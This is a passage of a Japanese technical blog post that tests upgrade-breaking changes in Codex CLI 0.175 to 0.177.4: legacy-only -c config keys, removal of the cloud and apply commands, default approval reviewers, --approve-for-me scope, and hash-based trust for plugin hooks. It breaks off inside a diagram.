---
title: "Codex CLI 0.177 実測：-c は旧設定キーしか受け付けず、codex cloud と apply は削除、プラグインの hook は内容ハッシュで信頼"
description: "OpenAI Codex CLI 0.175.0 から 0.177.4（2026-12-09〜12-13）には、スクリプトや自動化を止める変更がいくつかある。-c / --config は凍結された旧キー表しか受け付けず、表にないキーはエラーで終了する。codex cloud と codex apply は削除され、codex exec --cloud に置き換わった。プラグインは plugin.json で hook を宣言でき、信頼は宣言とバンドル全体のハッシュに結び付く。0.174.0、0.175.0、0.176.0-alpha.22、0.177.4 で、-c のキー検査、cloud コマンド削除後のエラー、既定の承認者、スレッドに保存される reviewer、--approve-for-me と /new、プラグイン hook のレビューと失効、hook がコマンドを止めたときモデルに返る内容を実測し、Claude Code、OpenCode、Hermes のやり方と比べた。"
author: Remy
pubDate: 2026-12-13T09:30:00+08:00
lang: ja
tags:
  - ai-agents
  - agent-harness
  - ai-coding
  - security
  - developer-tools
series: agent-harness
---

**先に結論：** Codex CLI を 0.174.0 から 0.177.4（最新の正式版、北京時間 2026-12-13 公開）に上げるとき、スクリプトが壊れやすいのは二か所だ。[1][2][3] 一つ目は、`-c` / `--config` が凍結された旧設定キーの表しか受け付けなくなったこと。表にないキーは `unknown configuration field` で終了コード 1 になる。0.175 自身が追加した `tui.max_conversation_width`、0.174 のヘルプが例に挙げていた `sandbox_permissions`、打ち間違えたキーもすべて対象だ。0.174 はこれらを黙って受け取っていた。二つ目は、`codex cloud` と `codex apply` が削除されたこと。旧コマンドは `unrecognized subcommand` になり、終了コードは 1 から 2 に変わる。Cloud タスクの投入は `codex exec --cloud --env <ID>` に移った。ほかに、プラグインが `plugin.json` で hook を宣言できるようになった。信頼は宣言とプラグインバンドル全体のハッシュに結び付くので、プラグインを更新すると hook は止まり、ツール呼び出しはそのまま実行される。リリースノートの「承認リクエストは既定であなたに届く」という項目は、正式版の利用者にとっては何も変わっていない。12 月上旬に alpha を使った人だけが古いスレッドを確認する必要がある。

| 今の状況 | やること |
| --- | --- |
| アップグレードしたい | `npm i -g @openai/codex@0.177.4`。`codex --version` が `codex-cli 0.177.4` を表示すれば完了 |
| スクリプトで `-c model=…`、`-c approval_policy=…`、`-c sandbox_mode=…` を使っている | 旧キー表に入っているのでそのまま動く。専用フラグがあるものは置き換える：`-m`、`-s`、TUI なら `-a` |
| 表にないキーを `-c` で渡している | アップグレード後はコマンド全体が失敗する。キーを `config.toml` か `[profiles.<名前>]` に書き、`-p <名前>` で選ぶ。機能の切り替えは `--enable` / `--disable` |
| どの `-c` が落ちるか先に知りたい | スクリプトのコマンドを 0.177.4 でそのまま実行する。失敗した行にキー名が出て、モデルへのリクエストは一度も送られない |
| CI で `codex cloud exec --env X "…"` を呼んでいる | `codex exec --cloud --env X "…"` に変える。機械で読むなら `--json` を付ける。`--attempts` と `--branch` に対応するオプションはない |
| `codex apply` / `codex a` で Cloud の diff を手元に当てている | CLI に代わりのコマンドはない。終了コード 1 を「未ログイン」と判定していないか確認する。今は 2 になる |
| 12 月 2 日〜8 日に 0.175 / 0.176 の alpha を使った | その間に作ったスレッドは `auto_review` を保存していて、0.177.4 で resume しても自動レビューのまま。resume 時に `-c 'approvals_reviewer="user"'` を付けて戻す |
| `--approve-for-me` に頼っている | 0.175 から、起動時の会話にだけ効く。`/new` で開いた会話は Ask for approval に戻る |
| hook 付きのプラグインを入れている | 起動時の「Hooks need review」でレビューするか、`/hooks` で `t` を押して信頼する。プラグインを更新するたびに信頼し直さないと hook は動かない |

<figure class="not-prose my-6"><svg viewBox="0 0 780 287" role="img" aria-label="0.177 の -c / --config の扱い（0.174 は何でも通した）" xmlns="http://www.w3.org/2000/svg" style="width:100%;height:auto;max-width:780px;display:block;margin:0 auto;font-family:inherit;color:inherit" fill="currentColor"><text x="10.0" y="24.0" font-size="15" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">0.177 の -c / --config の扱い（0.174 は何でも通した）</text><rect x="10.0" y="40.0" width="360.0" height="46.5" rx="5" fill="#3b82f6" fill-opacity="0.12" stroke="#3b82f6" stroke-opacity="0.55"/><text x="18.0" y="58.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">codex [exec] -c key=value</text><text x="18.0" y="76.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">-c はサブコマンドの前後どちらに書いても一つずつ検査される</text><rect x="410.0" y="40.0" width="360.0" height="75.5" rx="5" fill="#8b5cf6" fill-opacity="0.12" stroke="#8b5cf6" stroke-opacity="0.55"/><text x="418.0" y="58.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">凍結キー表 legacy_fields</text><text x="418.0" y="76.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">0.175 時点の設定キー名の一覧で、新しいキーは追加されない。</text><text x="418.0" y="90.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">区切りごとに照合し、map のキーは * で受ける。app-server サ</text><text x="418.0" y="105.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">ブコマンドは検査しない</text><line x1="370.0" y1="63.2" x2="408.0" y2="63.2" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M408.0,63.2 L402.6,65.9 L402.6,60.6 z" fill="currentColor" fill-opacity="0.6"/><line x1="590.0" y1="115.5" x2="200.0" y2="143.5" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M200.0,143.5 L205.2,140.5 L205.6,145.7 z" fill="currentColor" fill-opacity="0.6"/><line x1="590.0" y1="115.5" x2="590.0" y2="143.5" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M590.0,143.5 L587.4,138.1 L592.6,138.1 z" fill="currentColor" fill-opacity="0.6"/><rect x="10.0" y="145.5" width="370.0" height="90.0" rx="5" fill="#10b981" fill-opacity="0.12" stroke="#10b981" stroke-opacity="0.55"/><text x="18.0" y="163.5" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">表にある</text><text x="18.0" y="181.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">これまで通り TOML として config.toml を上書きする。非推奨の</text><text x="18.0" y="196.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">警告は出ない</text><text x="18.0" y="210.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">例：model、approval_policy、approvals_reviewer、sandbox_mode、</text><text x="18.0" y="225.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">shell_environment_policy.inherit、model_providers.&lt;名前&gt;.*</text><rect x="400.0" y="145.5" width="370.0" height="90.0" rx="5" fill="#ef4444" fill-opacity="0.12" stroke="#ef4444" stroke-opacity="0.55"/><text x="408.0" y="163.5" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">表にない</text><text x="408.0" y="181.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">Error: unknown configuration field `…` for -c/--config。終了</text><text x="408.0" y="196.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">コード 1、モデルへのリクエストは一度も送られない</text><text x="408.0" y="210.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">例：tui.max_conversation_width（0.175 の新キー）、</text><text x="408.0" y="225.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">sandbox_permissions（0.174 のヘルプ自身の例）、打ち間違い</text><rect x="10.0" y="251.5" width="760.0" height="26.0" rx="5" fill="#f59e0b" fill-opacity="0.14"/><text x="18.0" y="268.5" font-size="11" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">0.174：どのキーも受け取り、知らないキーは黙って無視、終了コード 0</text></svg></figure>

## 0.175 から 0.177 で変わったこと

前回は 0.174.0 まで扱った。その後の正式版は 0.175.0（北京時間 12-09）、0.176.0（12-11 未明）、0.176.1、0.177.0（12-11）、0.177.1、0.177.3（12-12）、0.177.4（12-13）。このうち 0.176.1、0.177.1、0.177.4 のリリースノートは空で、0.177.3 は同梱モデルカタログの既定モデルを GPT-6.3 Astra に変えただけだ。[1][2][3][4] harness の挙動に関わるのは次の項目になる。

- **`-c` を非推奨にし、旧キーに限定（#65357）。** ヘルプは「Deprecated. Override a legacy configuration key」に変わった。キーは凍結表に載っている必要があり、`--strict-config` なしでも表にないものは拒否される。[5]
- **`codex cloud`、`codex apply` を削除（#65173）、`codex exec --cloud` を追加（#65586）。**[6][7]
- **プラグインが hook を宣言できる（#65316）。** Agent Plugin の `plugin.json` から `extensions.com.openai.hooks` で hook ファイルを指せば、既存の hook レビューの流れに乗る。[8]
- **`--approve-for-me` は最初の会話だけ（#65563）。**[9]
- **承認は既定であなたへ（#66480）。** 0.176.0 のノートに書かれているが、実際には 0.175.0 にすでに入っている。後の節で扱う。[10]
- **0.177.0 の修正。** 自動コンパクション中に送った steer が、コンパクション後の最初のリクエストに入る（#66531）。ホストプログラムがモデルのステップごとにツールを絞れる（#66530）。hook がブロックや書き換えをしうる shell と patch の引数はモデルに送るメタデータに入らず、ブロック時に元のコマンドも返さない（#66517）。worker を再開するとき、ワークスペースのメタデータに対するサンドボックス保護を保つ（#66576）。[3][11]

## -c は凍結されたキー表しか受け付けない

0.174 の `-c key=value` は何でも通す裏口だった。キーはドット区切りのパスで、値は TOML として解釈し、解釈できなければ文字列として扱い、`config.toml` の上に重ねる。問題は何でも受け取ることだった。キーを打ち間違えても、そのバージョンにまだないキーでも、CLI は何も言わず、設定が効かないだけだった。0.175 はこの口を狭めた。新しい `legacy_fields.rs` は手書きの凍結表で、冒頭のコメントには新しい設定項目で作り直すなと書いてある。つまり今後追加される設定項目は `-c` では設定できない。[5] 検査はパスを区切りごとにたどり、`model_providers.<名前>` や `profiles.<名前>` のような map は `*` で任意のキーを受ける。`app-server` サブコマンドは検査しない。`codex exec resume` ではサブコマンドの前後両方の `-c` が検査される。

同じ `config.toml` で、0.174.0 と 0.177.4 に八つの `-c` を渡した。

![同じ八つの -c：0.174 はすべて終了コード 0。0.177 は model_reasoning_effort、approval_policy、shell_environment_policy.inherit、model_providers.mock.request_max_retries を通常どおり実行し、tui.max_conversation_width、sandbox_permissions、not_a_real_key、features.not_a_real_feature は unknown configuration field で終了コード 1](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/config-flag-legacy-keys.webp)

覚えておきたい点が三つある。一つ目に、0.177 は表にあるキーに対して非推奨の警告を出さない。「Deprecated」は `--help` にしか出てこないので、今動くからといって将来も動くとは限らない。二つ目に、`-c sandbox_permissions=["disk-full-read-access"]` は 0.174 のヘルプに載っていた例で、それが今は拒否される。三つ目に、エラーは起動時に起きるので、モデル側には一つのリクエストも届かない。CI に残るのはきれいな `Error:` 一行と終了コード 1 で、「設定が黙って効かないままジョブが走る」よりずっと追いやすい。今回の変更で一番役に立つのはこれだと思う。黙って起きていた誤りを目に見えるエラーに変えてくれる。代わりにスクリプトを一度直す必要がある。

なぜここまで締めるのか、PR 自体に長い説明はない。ただ隣の二つの PR が手がかりになる。#65578 は `-c` の利用状況を数えると同時に、「その `-c` を外せば TUI が共有のバックグラウンドサーバーを使えるか」を判定している。#65563 の説明にも、`--approve-for-me` が以前は Codex を組み込みの app server に追いやっていたとある。[12][9] 今の TUI は既定でローカルに常駐するバックグラウンドサーバーにつながり（`/status` の Local background server の行。0.174 でもすでにそうだった）、複数のターミナルウィンドウが一つのプロセスを共有する。`-c` 付きの起動はそこから外される。私の解釈では、任意の `-c` はその起動にしか意味のないものを変えうるが、共有サーバーはウィンドウごとに別の設定を覚えておけないので、組み込みサーバーに戻るしかない。`-c` を既知のキー表に凍結し、よく使う上書きを専用フラグに移せば、バックグラウンドサーバーは各オプションの扱い方が分かる。これは PR から推した解釈で公式の説明ではないが、新しいキーを表に入れない理由はこれで説明がつく。

#65578 は `-c` 付きの起動ごとに一回、使ったキー名ごとに一回、利用状況も送る。値は送らず、動的なキー名は伏せ、analytics の無効化設定に従う。[12] OpenAI は、誰がどの旧キーをまだ使っているかを見てから完全に外したいのだろう。

移行するなら次の順で進める。

| 旧い書き方 | 0.177.4 での挙動 | 置き換え先 |
| --- | --- | --- |
| `-c model="…"` | 動く | `-m …` |
| `-c sandbox_mode="…"` | 動く | `-s …` |
| `-c approval_policy="never"` | 動く（バナーに `approval: never`） | TUI では `-a never`。`codex exec` には `-a` がないので `-c` のままか profile に書く |
| `-c approvals_reviewer="…"` | 動く | 0.177 自身の WARNING もこの書き方を勧めているので残してよい |
| `-c features.<名前>=true` | 知らない機能はエラー | `--enable <名前>` / `--disable <名前>` |
| `-c tui.max_conversation_width=100` などの新キー | 終了コード 1 | `config.toml` に書く |
| 細かい `-c` をたくさん並べている | 表にないキーが一つでもあれば全体が失敗 | `[profiles.ci]` にまとめて `-p ci` |

## codex cloud と codex apply はなくなった

`codex cloud` は Cloud タスクを閲覧・投入するサブコマンド群（`exec`、`status`、`list`、`apply`、`diff`）で、`codex apply`（別名 `a`）は Cloud タスクの diff を `git apply` で手元に当てるコマンドだった。0.175 はこれらを cloud-tasks のクレートごと削除した。PR は 9,037 行を消し、87 行を足している。[6] 旧コマンドがそのままプロンプトとして会話を始めてしまわないように、`cloud`、`cloud-tasks`、`apply`、`a` は「引退した」ルートコマンドとして登録された。どうしてもこれらの語をプロンプトにしたいなら `codex -- apply` と書く。

![0.174：codex cloud と apply は ChatGPT 未ログインでエラー、終了コード 1。exec は --cloud を知らない（終了コード 2）。0.177：cloud、apply、a はどれも unrecognized subcommand で終了コード 2。codex exec --cloud は ChatGPT へのログインを求めて終了コード 1](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/cloud-apply-removed.webp)

スクリプトが一番引っかかりやすいのは終了コードだ。以前は未ログインのとき `codex cloud …` が 1 を返し、多くのラッパーは 1 を「ログインが必要」と解釈していた。今は clap の引数エラーの 2 になる。代わりの `codex exec --cloud` は保存済みの ChatGPT ログインでプロンプトを投入する。`--env` で保存済みの Cloud 環境を選び、指定しなければ作業ディレクトリの GitHub origin からプロジェクトを推定する。画像の添付と `--json` に対応し、`codex exec resume <UUID> --cloud` で既存の Cloud スレッドを続けられる。[7] 一対一の置き換えではない。`--attempts` と `--branch` はなくなり、`list`、`status`、`diff`、`apply` に当たる CLI コマンドもない。Cloud スレッドが承認やユーザー入力を必要とすると、`exec --cloud` は待たずにエラーで終了する。API キーしか設定していないと「Sign in with ChatGPT and reopen Codex to use Cloud.」を出して終了コード 1 になる。

## 承認の既定値：ノートには変更とあるが、正式版は変わっていない

0.176.0 のリリースノートの最初の項目は、承認リクエストが既定であなたに直接届き、自動レビューは `approvals_reviewer` で引き続き使える、というものだ。[2] 読むと「0.175 は自動レビューで、0.176 が手動に戻した」と受け取りやすい。PR を追い、実際に動かすと、経緯はこうなっている。

- 12 月 2 日、main に #65236 が入った。`approvals_reviewer` が未設定で、組み込みの openai provider を使い、`guardian_approval` が有効、実効権限が workspace-write、承認ポリシーが `on-request` か `granular` のとき、既定の reviewer を `auto_review` にする。[13]
- 12 月 8 日、#66480 がこの既定ロジックを丸ごと消した。未設定なら `user` になる。[10]
- どちらの PR も 0.175.0 のリリースブランチに入ったので、`auto_review` を既定にした正式版は一つも出ていない。その間に作られた alpha（0.176.0-alpha.22 など）だけが自動レビューだった。

<figure class="not-prose my-6"><svg viewBox="0 0 780 274" role="img" aria-label="approvals_reviewer 未設定のとき誰が承認するか（組み込み openai provider、workspace-write、on-request）" xmlns="http://www.w3.org/2000/svg" style="width:100%;height:auto;max-width:780px;display:block;margin:0 auto;font-family:inherit;color:inherit" fill="currentColor"><text x="10.0" y="22.0" font-size="14" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">approvals_reviewer 未設定のとき誰が承認するか（組み込み openai provider、workspace-write、on-request）</text><rect x="10.0" y="46.0" width="760.0" height="24.0" rx="3" fill="#3b82f6" fill-opacity="0.16"/><text x="18.0" y="62.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">バージョン</text><text x="220.0" y="62.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">既定の reviewer</text><text x="340.0" y="62.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">結果</text><rect x="10.0" y="72.0" width="760.0" height="26.0" rx="2" fill="#64748b" fill-opacity="0.03"/><text x="18.0" y="88.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.95">0.174.0（12-04）</text><rect x="214.0" y="76.0" width="112.0" height="18.0" rx="3" fill="#10b981" fill-opacity="0.22"/><text x="220.0" y="89.0" font-size="10.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">user</text><text x="340.0" y="88.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">昇格リクエストはあなたへ。exec では WARNING を出して即拒否</text><rect x="10.0" y="100.0" width="760.0" height="40.0" rx="2" fill="#64748b" fill-opacity="0.06"/><text x="18.0" y="116.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.95">main 12-02 #65236</text><rect x="214.0" y="104.0" width="112.0" height="18.0" rx="3" fill="#f59e0b" fill-opacity="0.22"/><text x="220.0" y="117.0" font-size="10.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">auto_review</text><text x="340.0" y="116.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">0.176.0-alpha.22 などの alpha はレビュー用サブエージェントへ回す。exec</text><text x="340.0" y="130.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">の WARNING も出ない</text><rect x="10.0" y="142.0" width="760.0" height="40.0" rx="2" fill="#64748b" fill-opacity="0.03"/><text x="18.0" y="158.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.95">main 12-08 #66480</text><rect x="214.0" y="146.0" width="112.0" height="18.0" rx="3" fill="#10b981" fill-opacity="0.22"/><text x="220.0" y="159.0" font-size="10.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">user</text><text x="340.0" y="158.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">あなたに戻す。二つの PR はどちらも 0.175.0 に入り、正式版で</text><text x="340.0" y="172.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">auto_review が既定になったことはない</text><rect x="10.0" y="184.0" width="760.0" height="26.0" rx="2" fill="#64748b" fill-opacity="0.06"/><text x="18.0" y="200.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.95">0.175.0 / 0.176.x / 0.177.4</text><rect x="214.0" y="188.0" width="112.0" height="18.0" rx="3" fill="#10b981" fill-opacity="0.22"/><text x="220.0" y="201.0" font-size="10.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">user</text><text x="340.0" y="200.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">0.174 と同じ。auto_review は明示設定か管理ポリシーの要求がある時だけ</text><rect x="10.0" y="222.0" width="760.0" height="42.0" rx="5" fill="#8b5cf6" fill-opacity="0.1" stroke="#8b5cf6" stroke-opacity="0.55"/><text x="18.0" y="240.0" font-size="10.6" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.92">スレッドは自分の reviewer を保存する。alpha で作ったスレッドは 0.177.4 で resume しても auto_review のまま。</text><text x="18.0" y="255.0" font-size="10.6" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.92">resume 時に -c &#x27;approvals_reviewer=&quot;user&quot;&#x27; を付ければ、その値がスレッドに保存し直される。</text></svg></figure>

組み込みの openai provider（ローカルの Responses 互換エンドポイントに向けた）を使い、`config.toml` に承認関連のキーを書かず、モデルにワークスペース外へのファイル作成を求めさせた。

![0.174.0、0.175.0、0.177.4 はどれも「configured to ask a human」の WARNING を出し、昇格リクエストを approval request failed で拒否、モデルへのリクエストは 2 回。0.176.0-alpha.22 は WARNING を出さず、レビュー用のリクエストを 4 回追加し、Automatic approval review failed で拒否、モデルへのリクエストは 6 回](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/default-reviewer-exec.webp)

リクエストヘッダーの `x-codex-turn-metadata` も一致する。0.174、0.175、0.177 のリクエストはどれも `auto_review_enabled: false`。alpha ではユーザーのリクエストが `true` で、その間に `thread_source: guardian_review`、読み取り専用サンドボックスのレビュー用リクエストが四つ挟まる。レビュー側が正しい JSON を返さなかったので、Codex の拒否メッセージははっきりこう書く。これはレビューの失敗であって操作が危険だという判断ではない、承認チェックを回避してはいけない。自動レビューは fail-closed で、レビューが壊れたら操作は実行されない。

reviewer の決まり方はこうだ。`-c approvals_reviewer=…` か `config.toml` に明示した値が優先され、次に管理設定の要求（`allowed_approvals_reviewers`）が来る。どちらもないときだけ既定値になり、0.175 以降の既定値は provider やサンドボックスに関係なく常に `user` だ。reviewer が `user` でポリシーが `on-request` のとき、`codex exec` はまず WARNING を出し、対話式の承認リクエストをその場で拒否する。ここは 0.174 と同じだ。

実際に手当てが要るのは古いスレッドだ。Codex は reviewer をスレッドに保存し、resume のときに引き継ぐ（前回書いたとおり、0.174 から `exec resume` はポリシーと reviewer を引き継ぐ）。alpha で作ったスレッドは `auto_review` を保存していて、0.177.4 で resume しても自動レビューのままになる。

![alpha で作ったスレッドを 0.177.4 で resume しても guardian_review のリクエストが 4 回出る。resume 時に一度 -c approvals_reviewer="user" を付けると手動承認に変わり、次にフラグなしで resume しても user のまま](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/resume-keeps-reviewer.webp)

直し方は 0.177 の WARNING 自身が書いているとおりだ。resume のときに一度 `-c 'approvals_reviewer="user"'` を付ける。新しい値がスレッドに保存し直され、以後は付けなくてよい。`approvals_reviewer` は凍結表に入っているので、この `-c` は今後も使える。逆に CI で自動レビューを使いたいなら、既定値に頼らず `approvals_reviewer = "auto_review"` を明示する。0.177.4 で明示すると、挙動は alpha の既定とまったく同じだった。

## --approve-for-me は最初の会話だけ

`--approve-for-me` は「workspace-write サンドボックスを使い、承認を自動レビューに回す」という意味だ。0.174 では起動時にこれを付けると、後から `/new` や `/resume` で開いた会話もこのプリセットを引き継ぎ、TUI は組み込みの app server を使わざるを得なかった。0.175 はこれを起動時の会話（新規起動、resume、fork のいずれも）に限った。その後の `/new` と `/resume` は通常の起動設定を使う。例外は `codex agents` で、そこではセッション全体に効く。[9] 権限の上書きがこれ一つだけなら、TUI はローカルのバックグラウンドサーバーにもつながるようになった。

![0.174.0：--approve-for-me で起動して /new を実行しても、/status は Permissions: Workspace (Approve for me) のまま。0.177.4：/new の後は Workspace (Ask for approval) になり、Server の行は Local background server](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/tui-approve-for-me-new.webp)

この範囲の切り方は正しいと思う。「代わりに承認して」というスイッチは、押したときに見ていた作業にだけ効くべきで、同じターミナルで後から開くものすべてに及ぶべきではない。TUI を一つ開いたまま `/new` を重ねて作業する人は、アップグレード後は二つ目の会話から承認が出るようになる。これは想定どおりの動きで、バグではない。

## プラグインが hook を持てるようになり、信頼は内容ハッシュに結び付く

Codex の Agent Plugin は agent-plugins.org の 1.0.0 マニフェスト形式を使う。0.174 では、ルートの `plugin.json` が hook を宣言していても Codex は読み飛ばしていた。0.175 からは、マニフェストに `"extensions": {"com.openai": {"hooks": "./.codex-plugin/hooks.json"}}` と書けば見つけてくれる。ファイルはバンドル内の通常ファイルである必要があり、シンボリックリンクはたどらない。hook はプラグインの stdio MCP サーバーと同じ、隔離された `PLUGIN_DATA` ディレクトリを使う。[8]

<figure class="not-prose my-6"><svg viewBox="0 0 780 368" role="img" aria-label="plugin.json で宣言した hook の信頼と、動かなくなる条件（0.177.4）" xmlns="http://www.w3.org/2000/svg" style="width:100%;height:auto;max-width:780px;display:block;margin:0 auto;font-family:inherit;color:inherit" fill="currentColor"><text x="10.0" y="24.0" font-size="15" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">plugin.json で宣言した hook の信頼と、動かなくなる条件（0.177.4）</text><rect x="10.0" y="40.0" width="240.0" height="75.5" rx="5" fill="#3b82f6" fill-opacity="0.12" stroke="#3b82f6" stroke-opacity="0.55"/><text x="18.0" y="58.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">plugin.json</text><text x="18.0" y="76.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">extensions.com.openai.hooks がバンドル内</text><text x="18.0" y="90.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">のファイルを指す（シンボリックリンクで外</text><text x="18.0" y="105.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">へ出られない）</text><rect x="270.0" y="40.0" width="240.0" height="61.0" rx="5" fill="#3b82f6" fill-opacity="0.12" stroke="#3b82f6" stroke-opacity="0.55"/><text x="278.0" y="58.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">hooks.json</text><text x="278.0" y="76.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">イベント、matcher、コマンド。例：</text><text x="278.0" y="90.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">PreToolUse ^Bash$</text><rect x="530.0" y="40.0" width="240.0" height="75.5" rx="5" fill="#8b5cf6" fill-opacity="0.12" stroke="#8b5cf6" stroke-opacity="0.55"/><text x="538.0" y="58.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">/hooks でレビュー</text><text x="538.0" y="76.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">新規・変更された hook はレビュー待ちで動</text><text x="538.0" y="90.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">かない。t で信頼すると config.toml に書</text><text x="538.0" y="105.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">かれる</text><line x1="250.0" y1="77.8" x2="268.0" y2="77.8" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M268.0,77.8 L262.6,80.4 L262.6,75.1 z" fill="currentColor" fill-opacity="0.6"/><line x1="510.0" y1="70.5" x2="528.0" y2="70.5" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M528.0,70.5 L522.6,73.1 L522.6,67.9 z" fill="currentColor" fill-opacity="0.6"/><line x1="650.0" y1="115.5" x2="650.0" y2="139.5" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M650.0,139.5 L647.4,134.1 L652.6,134.1 z" fill="currentColor" fill-opacity="0.6"/><rect x="290.0" y="141.5" width="480.0" height="61.0" rx="5" fill="#64748b" fill-opacity="0.12" stroke="#64748b" stroke-opacity="0.55"/><text x="298.0" y="159.5" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">[hooks.state.&quot;sample@test:…:pre_tool_use:0:0&quot;]</text><text x="298.0" y="177.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">trusted_hash = 宣言のハッシュ</text><text x="298.0" y="192.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">trusted_content_hash = プラグインバンドル全体のハッシュ</text><line x1="530.0" y1="202.5" x2="530.0" y2="224.5" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M530.0,224.5 L527.4,219.1 L532.6,219.1 z" fill="currentColor" fill-opacity="0.6"/><rect x="10.0" y="226.5" width="760.0" height="26.0" rx="3" fill="#f59e0b" fill-opacity="0.16"/><text x="18.0" y="243.5" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">実行のたびに：二つのハッシュは一致するか</text><line x1="200.0" y1="252.5" x2="200.0" y2="264.5" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M200.0,264.5 L197.4,259.1 L202.6,259.1 z" fill="currentColor" fill-opacity="0.6"/><line x1="580.0" y1="252.5" x2="580.0" y2="264.5" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M580.0,264.5 L577.4,259.1 L582.6,259.1 z" fill="currentColor" fill-opacity="0.6"/><rect x="10.0" y="266.5" width="370.0" height="61.0" rx="5" fill="#10b981" fill-opacity="0.12" stroke="#10b981" stroke-opacity="0.55"/><text x="18.0" y="284.5" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">一致</text><text x="18.0" y="302.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">hook を実行。PLUGIN_DATA はプラグイン専用のデータディレクト</text><text x="18.0" y="317.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">リ</text><rect x="400.0" y="266.5" width="370.0" height="61.0" rx="5" fill="#ef4444" fill-opacity="0.12" stroke="#ef4444" stroke-opacity="0.55"/><text 